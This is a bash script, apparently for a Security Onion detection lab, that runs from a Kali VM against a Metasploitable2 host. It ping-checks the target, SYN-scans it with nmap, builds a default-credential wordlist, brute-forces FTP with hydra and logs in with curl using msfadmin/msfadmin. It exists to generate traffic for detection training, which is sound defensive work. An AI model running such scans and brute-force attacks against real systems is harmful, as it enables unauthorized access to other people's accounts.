#!/bin/bash
# =====================================================================
#  UC02 - DEMO Brute-force FTP
#  Lab Security Onion - chay TREN MAY KALI (ATK)
#  ATK (Kali) 10.10.10.10  -->  MS2 (Victim) 10.10.10.30 : port 21/FTP
#  Chay:  sudo bash demo_bruteforce_ftp.sh   (nmap -sS can quyen root)
#  Chi dung trong lab co lap VMnet10. Muc tiêu: sinh traffic de SO phat hien.
# =====================================================================
set -u
TARGET=10.10.10.30
CYN='\e[1;36m'; YEL='\e[1;33m'; GRN='\e[1;32m'; RED='\e[1;31m'; NC='\e[0m'
say(){ echo -e "\n${CYN}==> $*${NC}"; }

if [ "$(id -u)" -ne 0 ]; then
  echo -e "${RED}Can quyen root (nmap -sS). Chay lai: sudo bash demo_bruteforce_ftp.sh${NC}"; exit 1
fi

clear
echo -e "${YEL}=====================================================${NC}"
echo -e "${YEL}  UC02 - DEMO BRUTE-FORCE FTP tren Metasploitable2${NC}"
echo -e "${YEL}  Kali 10.10.10.10  -->  MS2 ${TARGET}:21${NC}"
echo -e "${YEL}=====================================================${NC}"
sleep 2

say "Buoc 1/5 - Kiem tra may muc tieu con song (ping)"
ping -c 3 "$TARGET" || { echo "KHONG ping duoc MS2 -> kiem tra MS2 da bat chua, IP 10.10.10.30 chua."; }
sleep 2

say "Buoc 2/5 - Quet cong tim dich vu mo (nmap). Mong doi: thay 21/ftp mo."
nmap -sS -p 1-1024 -T4 "$TARGET"
sleep 3

say "Buoc 3/5 - Tao wordlist nho (chi de minh hoa brute-force trong lab)"
printf 'msfadmin\nadmin\nroot\nuser\nftp\n'      > users.txt
printf '123456\npassword\nadmin\ntoor\nmsfadmin\n' > pass.txt
echo "users.txt:"; cat users.txt
echo "pass.txt:";  cat pass.txt
sleep 2

say "Buoc 4/5 - Tan cong brute-force FTP bang hydra (-V hien tung lan thu)"
echo -e "${YEL}hydra -L users.txt -P pass.txt -t 4 -f -V -I ftp://${TARGET}${NC}"
sleep 1
hydra -L users.txt -P pass.txt -t 4 -f -V -I "ftp://${TARGET}"
sleep 2

say "Buoc 5/5 - Dang nhap FTP bang thong tin tim duoc (msfadmin/msfadmin) -> mong doi reply 230"
curl -s -v --max-time 15 "ftp://msfadmin:msfadmin@${TARGET}/" 2>&1 | sed -n '1,30p'
sleep 2

say "XONG phan tan cong."
echo -e "${GRN}nmap = recon (MITRE T1046) ; hydra = brute-force (MITRE T1110) toi ${TARGET}:21${NC}"
echo -e "${GRN}Gio mo SOC Console https://10.10.1.2 de xem Security Onion phat hien.${NC}"
